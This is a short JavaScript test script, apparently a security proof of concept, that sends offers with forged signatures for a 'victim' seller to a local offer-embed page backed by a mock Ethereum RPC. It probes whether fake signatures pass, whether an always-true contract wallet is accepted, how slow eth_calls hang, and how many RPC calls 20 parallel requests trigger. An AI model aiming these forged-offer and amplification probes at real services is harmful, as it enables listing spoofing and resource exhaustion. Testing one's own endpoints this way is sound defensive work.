import * as L from "./lib.mjs";
const { O, offer, enc, key } = L;
const base = "http://127.0.0.1:3301/embed/offer?o=";
const set = (o) => fetch("http://127.0.0.1:9545/__set", { method: "POST", body: JSON.stringify(o) });
const calls = async () => (await (await fetch("http://127.0.0.1:9545/__calls")).json());
const reset = () => fetch("http://127.0.0.1:9545/__reset");
const victim = "0x" + "ab".repeat(20);
const mk = (seller) => O.encodeSignedOffer({ offer: offer({ seller }), signature: "0x" + "11".repeat(32) + "22".repeat(32) + "1b" });
async function go(label, link) { const t = Date.now(); const r = await fetch(base + link); const h = await r.text(); const m = /offer-unavailable|offer-card/.exec(h)?.[0]; const reason = /<p[^>]*class="[^"]*">([^<]*signature[^<]*)</i.exec(h)?.[1] ?? /data-slot="card-description"[^>]*>([^<]*)/.exec(h)?.[1]; console.log(label, r.status, m, Date.now()-t,"ms", reason); }
await reset();
// A: fake signature, EOA seller
await go("A fake sig EOA", mk(victim));
console.log(" rpc calls:", (await calls()).map(c=>c.m).join(","));
// B: seller is a contract, wallet returns true for anything
await set({ codeFor: { [victim]: "0x6001" } }); await reset();
await go("B contract always-true", mk(victim));
console.log(" rpc calls:", (await calls()).map(c=>c.m).join(","));
// C: slow contract
await set({ delayCall: 60000 }); await reset();
await go("C slow eth_call", mk(victim));
console.log(" rpc calls after 9s:", (await calls()).map(c=>c.m).join(","));
await new Promise(r=>setTimeout(r,30000));
console.log(" rpc calls after +30s:", (await calls()).map(c=>c.m).join(","));
await set({ delayCall: 0 });
// D: per-request amplification, 20 parallel requests with EOA fake sig
await reset();
await Promise.all(Array.from({length:20},(_,i)=>go("D#"+i, O.encodeSignedOffer({ offer: offer({ seller: victim, title: "t"+i }), signature: "0x" + "11".repeat(32) + "22".repeat(32) + "1b" })))).catch(console.error);
console.log(" rpc calls for 20 requests:", (await calls()).length);
